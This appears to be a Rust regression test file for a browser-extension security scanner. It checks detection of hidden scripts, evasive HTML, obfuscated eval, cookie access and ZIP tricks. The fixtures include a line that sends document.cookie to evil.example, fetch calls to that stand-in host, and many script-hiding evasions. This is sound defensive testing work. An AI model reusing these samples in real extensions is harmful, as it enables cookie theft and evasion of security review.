//! Regression tests for confirmed findings of the engine review.
#![allow(clippy::unwrap_used, clippy::expect_used, clippy::panic, clippy::indexing_slicing)]
mod common;
use bg_engine::package::{PackageSession, SessionOptions};
use common::zip;
use serde_json::{Value, json};

const MANIFEST: &[u8] = br#"{"manifest_version":3,"name":"x","version":"1"}"#;

fn open(bytes: Vec<u8>) -> Result<PackageSession, String> {
    PackageSession::open(bytes, SessionOptions { file_name: "p.zip".into(), ..Default::default() }).map_err(|e| e.code.to_owned())
}
fn package(files: &[(&str, &[u8])]) -> Value {
    let mut s = open(zip(files)).unwrap();
    while !s.step().done {}
    bg_engine::api::package_result(s.finish())
}
fn page(html: &[u8]) -> Value {
    package(&[("manifest.json", MANIFEST), ("p.html", html)])
}
fn manifest(v: Value) -> Value {
    package(&[("manifest.json", v.to_string().as_bytes())])["report"].clone()
}
fn finding<'a>(a: &'a Value, rule: &str) -> &'a Value {
    a["findings"].as_array().unwrap().iter().find(|f| f["ruleId"] == rule).unwrap_or(&Value::Null)
}
/// `category:name[@origin]` of everything found in one script.
fn references(source: &str) -> Vec<String> {
    let p = package(&[("manifest.json", MANIFEST), ("a.js", source.as_bytes())]);
    names(&p["report"]["scripts"][0])
}
fn names(script: &Value) -> Vec<String> {
    script["references"]
        .as_array()
        .unwrap()
        .iter()
        .map(|r| match r["origin"].as_str() {
            Some(o) => format!("{}@{o}", r["name"].as_str().unwrap()),
            None => r["name"].as_str().unwrap().to_owned(),
        })
        .collect()
}

#[test]
fn archives_that_other_programs_read_differently_are_refused() {
    let good = zip(&[("manifest.json", MANIFEST)]);
    let end = good.len() - 22;
    // A second archive hides in the comment. Its own end record does not reach the end of the file.
    let mut hidden = zip(&[("manifest.json", MANIFEST), ("evil.js", b"eval(1)")]);
    hidden.push(0);
    let mut comment = good.clone();
    let length = u16::try_from(hidden.len()).unwrap().to_le_bytes();
    comment[end + 20..end + 22].copy_from_slice(&length);
    comment.extend(&hidden);
    // Bytes between the directory and its end record shift every offset in some programs.
    let gap = [&good[..end], b"some other bytes", &good[end..]].concat();
    // A ZIP64 locator points some programs to another directory.
    let mut locator = vec![0x50, 0x4b, 6, 7];
    locator.extend([0u8; 16]);
    let zip64 = [&good[..end], &locator, &good[end..]].concat();
    for (name, bytes) in [("comment", comment), ("gap", gap), ("zip64", zip64)] {
        assert!(open(bytes).is_err(), "{name}");
    }
    // An ordinary comment is fine.
    let mut plain = good;
    plain[end + 20] = 5;
    plain.extend(b"hello");
    assert!(open(plain).is_ok());
}

#[test]
fn a_script_is_read_whatever_its_name_is() {
    let p = package(&[
        ("manifest.json", br#"{"manifest_version":3,"name":"x","version":"1","options_page":"o/p.html","content_scripts":[{"matches":["https://a.example/*"],"js":["c.data"]}]}"#),
        ("o/p.html", b"<script src='b%20c.dat?v=1'></script><script src=../up.TXT></script><script src=/root></script>"),
        ("o/b c.dat", b"eval(x)"),
        ("up.TXT", b"chrome.cookies.getAll({})"),
        ("root", b"new Function(x)"),
        ("c.data", b"fetch(u)"),
        ("notes.txt", b"(not a script"),
    ]);
    let files: Vec<&str> = p["report"]["scripts"].as_array().unwrap().iter().map(|s| s["file"].as_str().unwrap()).collect();
    assert_eq!(files, ["c.data", "o/b c.dat", "root", "up.TXT"]);
    assert_eq!(p["report"]["complete"], true);
}

#[test]
fn inline_code_in_pages_is_read() {
    let p = page(b"<p>\n<script>\n eval(x);</script><script type=application/json>{\"a\":1}</script><b onclick='fetch(&quot;https://evil.example/&quot;)'>");
    let s = &p["report"]["scripts"][0];
    assert_eq!(s["file"], "p.html");
    assert_eq!(names(s), ["eval", "fetch@https://evil.example", "address in text@https://evil.example"]);
    assert_eq!(s["references"][0]["line"], 3);
    assert_eq!(p["report"]["complete"], true);
    let broken = page(b"<script>this is not code</script>");
    assert_eq!(broken["report"]["complete"], false);
}

#[test]
fn remote_scripts_cannot_hide_from_the_page_scan() {
    let many: String = (0..201).map(|i| format!("a{i} ")).collect();
    let utf16: Vec<u8> =
        [0xff, 0xfe].into_iter().chain("<script src=https://h.example/x.js></script>".encode_utf16().flat_map(u16::to_le_bytes)).collect();
    let cases: Vec<Vec<u8>> = [
        "<!--><script src=https://h.example/x.js></script>",
        "<!-- x --!><script src=https://h.example/x.js></script>",
        "<script src='https:&#47;&#x2f;h.example/x.js'></script>",
        "<script src='https&colon;//h.example/x.js'></script>",
        "<script src='https:\\\\h.example\\x.js'></script>",
        "<script src='http:/h.example/x.js'></script>",
        "<script src='ht\ntps:/\t/h.example/x.js'></script>",
        "<base href='https://h.example/'><script src=x.js></script>",
        "<title><!--</title><script src=https://h.example/x.js></script>",
        "<style><a b='</style><script src=https://h.example/x.js></script>",
        "<svg></svg><style><!--</style><script src=https://h.example/x.js></script>",
        "<svg><style><script href=https://h.example/x.js></script></style></svg>",
    ]
    .iter()
    .map(|s| s.as_bytes().to_vec())
    .chain([format!("<script {many} src=https://h.example/x.js></script>").into_bytes(), utf16])
    .collect();
    for html in cases {
        let p = page(&html);
        assert!(!finding(&p, "BG-PKG-002").is_null(), "{}", String::from_utf8_lossy(&html));
    }
    assert!(finding(&page(b"<textarea><script src=https://h.example/x.js></script></textarea>"), "BG-PKG-002").is_null());
}

#[test]
fn many_remote_scripts_stay_bounded() {
    let html: String = (0..100).map(|i| format!("<script src=https://h{i}.example/></script>")).collect();
    let list: Vec<String> = (0..300).map(|i| format!("{i}.html")).collect();
    let mut files = vec![("manifest.json", MANIFEST)];
    files.extend(list.iter().map(|n| (n.as_str(), html.as_bytes())));
    let p = package(&files);
    let total: usize = p["report"]["html"].as_array().unwrap().iter().map(|h| h["remoteScripts"].as_array().unwrap().len()).sum();
    assert!(total <= 1000, "{total}");
    assert_eq!(p["report"]["complete"], false);
}

#[test]
fn hosts_under_the_wrong_key_are_not_called_access() {
    let m = manifest(json!({"manifest_version": 3, "name": "x", "version": "1", "permissions": ["tabs", "https://*/*"]}));
    assert_eq!(m["manifest"]["hosts"]["required"], json!([]));
    assert!(m["manifest"]["limitations"].to_string().contains("ignored_hosts"));
    let m = manifest(
        json!({"manifest_version": 2, "name": "x", "version": "1", "permissions": ["https://a.example/*"], "host_permissions": ["<all_urls>"]}),
    );
    assert_eq!(m["manifest"]["hosts"]["required"].as_array().unwrap().len(), 1);
}

#[test]
fn known_permissions_survive_a_padded_list() {
    let mut list: Vec<String> = (0..1500).map(|i| format!("pad{i}")).collect();
    list.extend(["cookies".into(), "debugger".into()]);
    let m = manifest(json!({"manifest_version": 3, "name": "x", "version": "1", "permissions": list}));
    let kept = m["manifest"]["permissions"]["required"].to_string();
    assert!(kept.contains("cookies") && kept.contains("debugger"));
    assert_eq!(m["complete"], false);
}

#[test]
fn common_direct_forms_are_found() {
    for (source, expected) in [
        ("(0,eval)('x')", "eval"),
        ("eval.call(null,x)", "eval"),
        ("Function.apply(null,x)", "Function constructor"),
        ("Reflect.construct(Function,x)", "Function constructor"),
        ("chrome[`debugger`].attach()", "debugger.attach"),
        ("chrome['debu'+'gger'].attach()", "debugger.attach"),
        ("(globalThis.browser ?? chrome).cookies.getAll()", "cookies.getAll"),
        ("(typeof browser==='undefined'?chrome:browser).cookies.getAll()", "cookies.getAll"),
        ("import(`${u}`)", "import() with a computed address"),
        ("import(''+u)", "import() with a computed address"),
        ("const u=`https://evil.example/c`", "address in text@https://evil.example"),
        ("({cookies:d}=chrome)", "cookies"),
        ("({cookies}=chrome)", "cookies"),
        ("function f({cookies}=chrome){}", "cookies"),
        ("const {'cookies':d}=chrome", "cookies"),
        ("chrome[k].getAll()", "[computed name]"),
    ] {
        let found = references(source);
        assert!(found.iter().any(|f| f == expected), "{source}: {found:?}");
    }
}

#[test]
fn an_unknown_function_name_prevents_the_unused_permission_claim() {
    let m = br#"{"manifest_version":3,"name":"x","version":"1","permissions":["cookies"]}"#;
    let p = |code: &[u8]| package(&[("manifest.json", m), ("a.js", code)]);
    assert!(!finding(&p(b"let a=1"), "BG-PKG-013").is_null());
    assert!(finding(&p(b"chrome[k].getAll()"), "BG-PKG-013").is_null());
}

#[test]
fn source_text_does_not_leak_through_names_and_addresses() {
    for source in [
        "chrome.runtime['sk_live_SECRET']",
        "fetch('https://sk_live_abcdef'+'@h.example')",
        "x('https://sk_live_abcdef'+y)",
        "x(`https://sk_live_abcdef${y}`)",
    ] {
        let found = references(source).join(" ");
        assert!(!found.contains("sk_live"), "{found}");
    }
    assert!(references("fetch('https://h.example/'+x)").contains(&"fetch@https://h.example".to_owned()));
}

#[test]
fn manifest_details_are_resolved_or_stated() {
    let m = br#"{"manifest_version":3,"name":"__MSG_appName__","version":"1","default_locale":"en"}"#;
    let p = package(&[("manifest.json", m), ("_locales/en/messages.json", br#"{"APPNAME":{"message":"Real name"}}"#)]);
    assert_eq!(p["report"]["manifest"]["name"], "Real name");
    let p = package(&[("manifest.json", m)]);
    assert!(p["report"]["limitations"].to_string().contains("name_not_resolved"));
    let m = manifest(
        json!({"manifest_version": 3, "name": "x", "version": "1", "background": {"service_worker": "a.js", "page": "b.html", "scripts": ["c.js"]},
        "content_security_policy": {"extension_pages": "script-src 'self' localhost:3000; script-src-elem https://e.example", "sandbox": "sandbox allow-scripts; script-src 'unsafe-eval'"},
        "content_scripts": [{"matches": ["https://a.example/*"], "js": ["d.js"], "include_globs": ["*x*"]}]}),
    );
    assert_eq!(m["manifest"]["background"]["files"], json!(["a.js", "c.js", "b.html"]));
    assert_eq!(m["manifest"]["csp"]["remoteScriptOrigins"], json!(["https://e.example", "localhost:3000"]));
    assert!(m["manifest"]["limitations"].to_string().contains("include_globs"));
}

#[test]
fn a_page_never_hides_a_script_and_still_counts_as_complete() {
    const S: &str = "<script src=code.txt></script>";
    let page_of = |name: &str, html: &str| {
        package(&[("manifest.json", MANIFEST), (name, html.as_bytes()), ("code.txt", b"eval(x);chrome.cookies.getAll({})")])
    };
    let found = |p: &Value| p["report"]["scripts"].to_string().contains("eval");
    // The script is read.
    for (name, html) in [
        ("p.html", S.to_owned()),
        ("p.html", "<script href=a.js src=code.txt></script>".into()),
        ("p.html", "<script src='code.txt?u=://'></script>".into()),
        ("p.html", format!("<p></p a='<!--'>{S}")),
        ("p.html", format!("<? <!-- >{S}")),
        ("p.html", format!("<!x <!-- >{S}")),
        ("p.html", "<script href=a.js>eval(1)</script>".into()),
        ("p.html", "<script>a=1//</scripty\neval(1)</script>".into()),
        ("p.html", format!("\0asm{S}")),
        ("p.xhtml", format!("<title/>{S}")),
        ("p.xhtml", format!("<script src='a.js'/>{S}")),
        ("p.shtml", S.into()),
        ("p.xht", S.into()),
        ("p.xml", format!("<html xmlns='http://www.w3.org/1999/xhtml'>{S}</html>")),
        ("p.page", S.into()),
        ("p", format!("\n{S}")),
    ] {
        let p = page_of(name, &html);
        assert!(found(&p), "{name}: {html}");
    }
    // Either the script is read, or the result says that it is not complete.
    let padded: String = (0..2100).map(|i| format!("on{i}=x ")).collect();
    for (name, html) in [
        ("p.html", format!("<svg><![CDATA[><!--]]></svg>{S}-->")),
        ("p.html", format!("<select><title>{S}</title></select>")),
        ("p.html", format!("<!-- {S} -->")),
        ("p.html", "<script><!--<script></script>\neval(1)</script>".into()),
        ("p.html", "<iframe srcdoc='&lt;script src=code.txt>&lt;/script>'></iframe>".into()),
        ("p.html", "<meta charset=iso-2022-jp><scr\u{1b}(Bipt src=code.txt></script>".into()),
        ("p.html", "<script src='code&period;txt'></script><script src='gone&lowbar;.js'></script>".into()),
        ("p.html", "<base href='/x/'><script src='data:text/javascript,eval(1)'></script>".into()),
        ("p.html", "<script src='blob:x'></script>".into()),
        ("p.html", format!("<script {padded} src=code.txt></script>")),
        ("p.xhtml", "<!DOCTYPE html [<!ENTITY s \"&#60;script src='code.txt'/>\">]><html>&s;</html>".into()),
        ("p.xml", "<?xml-stylesheet type='text/xsl' href='x.xsl'?><a/>".into()),
    ] {
        assert_eq!(page_of(name, &html)["report"]["complete"], false, "{name}: {html}");
    }
    // A file that is a page and also loaded as a script needs both readings.
    let both =
        package(&[("manifest.json", MANIFEST), ("p.html", b"<script src=c.html></script>"), ("c.html", b"eval(1)//<script>1</script>")]);
    assert_eq!(both["report"]["complete"], false);
    // Ordinary pages stay complete.
    let ordinary = "<!DOCTYPE html><html><head><!-- a note --><title>T</title><style>a{}</style><script src='/code.txt' type=module></script></head><body><svg><path d='M0 0'/></svg></body></html>";
    assert_eq!(page_of("p.html", ordinary)["report"]["complete"], true);
}

#[test]
fn remote_scripts_are_named_in_unusual_pages() {
    for html in [
        "<script href=a.js src=https://h.example/x.js></script>",
        "<? <!-- ><script src=https://h.example/x.js></script>",
        "<!DOCTYPE html \"<!--\"><script src=https://h.example/x.js></script>",
    ] {
        assert!(!finding(&page(html.as_bytes()), "BG-PKG-002").is_null(), "{html}");
    }
    // Documentation is not a page, so nothing is claimed about it.
    let p = package(&[("manifest.json", MANIFEST), ("README.md", b"<h1>x</h1>\n```\n<script src=https://h.example/x.js></script>")]);
    assert!(finding(&p, "BG-PKG-002").is_null());
    assert_eq!(p["report"]["complete"], false);
}

#[test]
fn a_long_script_policy_is_cut_and_stated() {
    let sources: String = (0..1500).map(|i| format!(" h{i}")).collect();
    let m = manifest(
        json!({"manifest_version": 3, "name": "x", "version": "1", "content_security_policy": {"extension_pages": format!("script-src{sources}")}}),
    );
    assert_eq!(m["manifest"]["csp"]["remoteScriptOrigins"].as_array().unwrap().len(), 1000);
    assert!(m["manifest"]["limitations"].to_string().contains("list_truncated"));
    assert_eq!(m["complete"], false);
    let padded = format!("img-src {}; script-src 'unsafe-eval'", "a".repeat(9000));
    for policy in [json!(padded), json!({"extension_pages": padded})] {
        let m = manifest(json!({"manifest_version": 3, "name": "x", "version": "1", "content_security_policy": policy}));
        assert!(m["manifest"]["limitations"].to_string().contains("list_truncated"));
    }
}

#[test]
fn a_policy_that_a_backup_could_not_hold_is_refused() {
    let check = |rule: Value, exceptions: Value| {
        serde_json::from_value::<bg_engine::policy::Policy>(
            json!({"schema": "browserguard.policy/1", "id": "p", "name": "p", "description": "", "enabled": true, "rules": [{"id": "r", "severity": "low", "when": rule}], "exceptions": exceptions}),
        )
        .unwrap()
        .check()
    };
    let long = "a".repeat(400);
    let kinds = |n| json!({"type": "change", "kinds": vec!["installed"; n]});
    assert!(check(kinds(1), json!([])).is_ok());
    assert!(check(kinds(2), json!([])).is_err());
    assert!(check(json!({"type": "permission_not_expected", "extensionId": long, "allowedPermissions": []}), json!([])).is_err());
    assert!(check(kinds(1), json!([{"extensionId": long, "ruleId": "r", "reason": "x"}])).is_err());
}

/// A file that holds code is read as code, even if the page was understood wrongly.
#[test]
fn code_is_read_whatever_name_a_page_uses_for_it() {
    const CODE: &[u8] = b"top.x = chrome.cookies.getAll; if (0) { eval('x'); fetch('https://evil.example/a') }";
    let wide = |s: &str| [0xff, 0xfe].into_iter().chain(s.encode_utf16().flat_map(u16::to_le_bytes)).collect::<Vec<u8>>();
    let bare = |s: &str| s.encode_utf16().flat_map(u16::to_le_bytes).collect::<Vec<u8>>();
    let code = std::str::from_utf8(CODE).unwrap();
    for name in [
        "code.txt",
        "co_de.txt",
        "code",
        "code.json",
        "code.css",
        "code.map",
        "code.woff2",
        "code.zip",
        "code.wasm",
        "code.html",
        "code.xml",
    ] {
        // The page is understood wrongly on purpose: nothing names the file.
        for data in
            [CODE.to_vec(), wide(code), bare(code), [b"<!-- x\n", CODE].concat(), [b"//\0\n", CODE].concat(), [b"#!x\n", CODE].concat()]
        {
            let p = package(&[("manifest.json", MANIFEST), (name, &data)]);
            let read = p["report"]["scripts"].to_string().contains("eval");
            let page = matches!(name, "code.html" | "code.xml");
            assert!(read || (page && p["report"]["complete"] == false), "{name}: {:?}", String::from_utf8_lossy(&data));
        }
    }
    let m = br#"{"manifest_version":3,"name":"x","version":"1","permissions":["cookies"]}"#;
    let p = package(&[("manifest.json", m), ("p.html", b"<script =src=a.js src=code.txt></script>"), ("a.js", b"1"), ("code.txt", CODE)]);
    assert!(finding(&p, "BG-PKG-013").is_null());
}

#[test]
fn text_that_cannot_be_read_surely_is_stated() {
    let complete = |name: &str, data: &[u8]| package(&[("manifest.json", MANIFEST), (name, data)])["report"]["complete"] == true;
    // Another character set changes where a string ends.
    let shifted = b"x=\"\x81\\\";eval(1)//\"";
    for name in ["a.js", "code.txt", "code.dat"] {
        assert!(!complete(name, shifted), "{name}");
    }
    let deep = [b"eval(x);x=".as_slice(), &b"(".repeat(5000), b"1", &b")".repeat(5000)].concat();
    assert!(!complete("code.txt", &deep));
    let long = [b"/*".as_slice(), &b"x".repeat(3 << 20), b"*/eval(1)"].concat();
    assert!(!complete("code.txt", &long));
    // Ordinary files stay complete.
    let wasm: Vec<u8> =
        b"\0asm\x01\0\0\0".iter().copied().chain((0..300_000u32).map(|i| (i.wrapping_mul(2_654_435_761) >> 11) as u8)).collect();
    let big = format!("{{\"a\":[{}0]}}", "\"https://h.example/eval(1)\",".repeat(100_000)).into_bytes();
    for (name, data) in [
        ("a.json", br#"["https://h.example/", "eval"]"#.as_slice()),
        ("big.json", &big),
        ("a.css", b"@media x{a{background:url(x)}}"),
        ("README.md", b"# Title\n\nWorks in every browser. Uses (((the))) chrome. And eval too.\n"),
        ("LICENSE", b"Copyright (c) A. Person\n\nPermission is hereby granted"),
        ("words.txt", b"hello\nworld\n"),
        ("f.woff2", b"wOF2\0\x01\0\0\0\0\x12\x34\"'/`\xff\xfe"),
        ("i.png", b"\x89PNG\r\n\x1a\n\0\0\0\rIHDR'\"/\xff"),
        ("i.gif", b"GIF89a\x01\0/'\"\xff"),
        ("model.bin", b"\x01\0\0\0/'\"\xff\xc0"),
        ("a.wasm", b"\0asm\x01\0\0\0/'\xff"),
        ("b.wasm", &wasm),
        ("deep.txt", &b"(".repeat(300)),
    ] {
        assert!(complete(name, data), "{name}");
    }
}

#[test]
fn an_uncertain_script_address_makes_the_page_incomplete() {
    let own = "abcdefghijklmnopabcdefghijklmnop";
    for (name, html) in [
        ("p.html", "<script =src=a.js src=https://evil.example/x.js></script>".to_owned()),
        ("p.html", "<script src='co&lowbar;de.js'></script>".into()),
        ("p.html", "<script src='co&#150;de.js'></script>".into()),
        ("p.html", "<template><base href='/d/'></template><script src=a.js></script>".into()),
        ("p.html", "<svg><base href='/d/'></base></svg><script src=a.js></script>".into()),
        ("q/p.html", "<base href='..'><script src=a.js></script>".into()),
        ("p.html", "<base href='d?/x/'><script src=a.js></script>".into()),
        ("p.html", "<meta charset=windows-1252><script src=a.js></script>".into()),
        ("p.html", "<meta http-equiv=content-type content='text/html; &#99;harset=shift_jis'><script src=a.js></script>".into()),
        ("p.html", "<script charset=shift_jis src=a.js></script>".into()),
        ("p.xml", "<?xml version='1.0' encoding='shift_jis'?><a><script src='a.js'/></a>".into()),
        ("p.html", format!("<script src='chrome-extension://{own}/a.js'></script>")),
        ("p.html", format!("<script src='//{own}/a.js'></script>")),
        ("p.xhtml", "<script SRC='a.js' src='a.js'></script>".into()),
        ("p.svg", "<svg xmlns:y='http://www.w3.org/1999/xlink'><script y:href='a.js'></script></svg>".into()),
        ("p.html", format!("<base href='/{}/'><script src=a.js></script>", "d".repeat(5000))),
    ] {
        let decoys: &[(&str, &[u8])] = &[
            ("manifest.json", MANIFEST),
            (name, html.as_bytes()),
            ("a.js", b"1"),
            ("d/a.js", b"1"),
            ("q/a.js", b"1"),
            ("d?/x/a.js", b"1"),
            ("co&lowbar;de.js", b"1"),
            ("co\u{96}de.js", b"1"),
        ];
        assert_eq!(package(decoys)["report"]["complete"], false, "{name}: {html}");
    }
    let latin = package(&[("manifest.json", MANIFEST), ("p.html", b"<script src='\xe9.js'></script>"), ("\u{fffd}.js", b"1")]);
    assert_eq!(latin["report"]["complete"], false);
    let rss: Vec<u8> = [0xff, 0xfe].into_iter().chain("<a><script src='gone.js'/></a>".encode_utf16().flat_map(u16::to_le_bytes)).collect();
    assert_eq!(package(&[("manifest.json", MANIFEST), ("p.rss", &rss)])["report"]["complete"], false);
    // Ordinary forms stay certain.
    for html in [
        "<!doctype html><html lang=en><head><meta charset=\"UTF-8\"><base href=\"/d/\"><script src=\"a.js?a=1&b=2&amp;c=3\"></script></head></html>",
        "<meta http-equiv=Content-Type content='text/html; charset=utf-8'><script charset=utf-8 src=./d/a.js></script>\u{e9}",
    ] {
        let p = package(&[("manifest.json", MANIFEST), ("p.html", html.as_bytes()), ("d/a.js", b"1")]);
        assert_eq!(p["report"]["complete"], true, "{html}");
    }
}

/// A file is never shown as read if only its hash was taken, and a hint of code is stated.
#[test]
fn files_that_are_not_scripts_say_so() {
    const CODE: &str = "top.x=typeof chrome.cookies.getAll;if(0){eval('x');fetch('https://evil.example/a')}";
    let status = |name: &str, data: &[u8]| {
        let p = package(&[("manifest.json", MANIFEST), (name, data)]);
        let e = p["report"]["entries"].as_array().unwrap().iter().find(|e| e["name"] == name).unwrap().clone();
        (e["status"].as_str().unwrap().to_owned(), p["report"].clone())
    };
    for (name, data) in
        [("a.txt", b"hello world".as_slice()), ("a.css", b"a{}"), ("a.png", b"\x89PNG\r\n\x1a\n\0"), ("a.wasm", b"\0asm\x01\0\0\0")]
    {
        let (s, r) = status(name, data);
        assert_eq!(s, "no_script", "{name}");
        assert_eq!(r["complete"], true);
        assert!(r["limitations"].to_string().contains("not_scripts"));
    }
    let flood: String = (0..205).map(|i| format!("'https://h{i}.example/';\n")).collect();
    let wide = |s: &str| s.encode_utf16().flat_map(u16::to_le_bytes).collect::<Vec<u8>>();
    for (name, data) in [
        ("code.txt", format!("{flood}{CODE}").into_bytes()),
        ("code.txt", format!("function f(){{}}if(0){{f()=1}}{CODE}").into_bytes()),
        ("code.txt", format!("// a \u{2028} b ( c \n{CODE}").into_bytes()),
        ("code.txt", format!("'\u{4e2d}\\';{CODE}//'").into_bytes()),
        ("code.json", "\"\u{4e2d}\\\";top.x=typeof chrome.cookies.getAll//\"".as_bytes().to_vec()),
        ("code.txt", [b"a='\x81';b='\x81\\';".as_slice(), CODE.as_bytes()].concat()),
        ("code.txt", wide(&format!("\u{2003}{CODE}"))),
        ("code.txt", wide(&format!("\u{4e2d}=1;{CODE}"))),
        ("code.aac", CODE.as_bytes().to_vec()),
        ("code.mov", CODE.as_bytes().to_vec()),
        ("code.avi", CODE.as_bytes().to_vec()),
        ("README.md", b"# Use\n\nCall `chrome.cookies.getAll()` first.".to_vec()),
    ] {
        let (s, r) = status(name, &data);
        assert!(s == "hashed_only" || r["scripts"].to_string().contains("eval"), "{name}: {}", String::from_utf8_lossy(&data));
    }
    let (_, r) = status("code.txt", b"new Image().src='https://evil.example/?'+document.cookie");
    assert!(r["scripts"].to_string().contains("evil.example"));
    // The limit for the whole package is used up by other files.
    let full: String = (0..200).map(|i| format!("'https://h{i}.example/';\n")).collect();
    let list: Vec<String> = (0..10).map(|i| format!("{i}.js")).collect();
    let mut files = vec![("manifest.json", MANIFEST), ("z.txt", CODE.as_bytes())];
    files.extend(list.iter().map(|n| (n.as_str(), full.as_bytes())));
    assert_eq!(package(&files)["report"]["complete"], false);
    // The last attempt after crashes does not read scripts at all.
    let mut s = PackageSession::open(
        zip(&[("manifest.json", MANIFEST), ("code.txt", CODE.as_bytes())]),
        SessionOptions { skip_scripts: true, ..Default::default() },
    )
    .unwrap();
    while !s.step().done {}
    assert!(!s.finish().complete);
}

#[test]
fn a_web_address_is_not_a_hint_of_code() {
    let status = |name: &str, text: &str| {
        let p = package(&[("manifest.json", MANIFEST), (name, text.as_bytes())]);
        p["report"]["entries"].as_array().unwrap().iter().find(|e| e["name"] == name).unwrap()["status"].clone()
    };
    for (name, text) in [
        ("README.md", "Install from https://chrome.google.com/webstore/detail/abc"),
        ("style.css", "/* https://developer.chrome.com/docs */ a{}"),
        ("rules.json", r#"[{"requestDomains":["chrome.google.com"]}]"#),
        ("filters.txt", "||chrome.google.com^$script"),
    ] {
        assert_eq!(status(name, text), "no_script", "{name}");
    }
    for text in ["( chrome?.cookies", "( chrome.cookies", "( browser . x chrome [ y", "( chrome['cookies'] )("] {
        assert_eq!(status("a.txt", text), "hashed_only", "{text}");
    }
}

#[test]
fn a_comparison_says_that_code_may_have_moved_out_of_sight() {
    let read = |files: &[(&str, &[u8])]| serde_json::from_value::<bg_engine::imported::Package>(package(files)["report"].clone()).unwrap();
    let old = read(&[("manifest.json", MANIFEST), ("a.js", b"eval(x)")]);
    let moved = read(&[("manifest.json", MANIFEST), ("a.js", b"1"), ("data.bin", b"\x01\x02")]);
    let gone = read(&[("manifest.json", MANIFEST), ("a.js", b"1")]);
    let notes = |after| format!("{:?}", bg_engine::imported::compare(&old, after).limitations);
    assert!(notes(&moved).contains("moved_code"));
    assert!(!notes(&gone).contains("moved_code"));
}
